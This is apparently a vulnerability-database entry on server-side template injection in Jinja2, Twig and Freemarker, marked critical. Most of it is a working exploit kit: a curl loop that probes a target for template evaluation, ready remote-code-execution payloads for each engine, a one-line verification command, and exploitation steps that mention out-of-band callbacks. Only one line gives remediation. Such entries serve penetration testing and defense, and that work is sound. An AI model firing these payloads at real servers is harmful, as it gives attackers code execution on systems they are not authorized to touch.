---
title: SSTI Template Injection → RCE (Jinja2 / Twig / Freemarker)
cve: None (implementation flaw)
severity: critical
cvss: 9.0
product: Template engines (Python/Java/PHP server-side rendering)
versions: Any
ports: 80, 443
keywords: ssti, template injection, jinja2, twig, freemarker, rce
entry: User input is concatenated into the template string
verified: false
sources: Compiled from public sources (implementation flaw class)
---

## Fingerprinting

- User input echoed in pages/emails (`Hello {{name}}`);
- Error pages reveal the template engine name (Jinja2/Twig/Freemarker/Thymeleaf).

## Prerequisites

- Input enters the template **source** (rather than being passed as a variable).

## PoC

```bash
# 1) Probing (try all three syntaxes)
for p in '7*7' '{{7*7}}' '${7*7}' '#{7*7}' '{{7*"7"}}'; do
  echo "== $p"; curl -s "https://target/greet?name=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p")" | grep -o '49\|7777777' | head -2
done
# Echo of 49 = the engine is evaluating
```

```bash
# 2) Jinja2 → RCE
# {{ cycler.__init__.__globals__.os.popen('id').read() }}
# 3) Twig → RCE (Twig 1.x/2.x)
# {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
# 4) Freemarker → RCE
# <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

```bash
# 5) One-command verification (Jinja2)
curl -s 'https://target/greet' --get --data-urlencode "name={{7*7}}" | grep -o 49
```

## Exploitation Steps

1. Probe the engine with the three syntaxes;
2. Use the engine's RCE payload, starting with `id`;
3. If no echo, use out-of-band (DNS/HTTP);
4. Evidence: echoed output or out-of-band logs.

## Remediation and Mitigation

- Pass user input only as variables; forbid template string concatenation; sandbox the engine.

## References

- OWASP SSTI; CWE-1336.
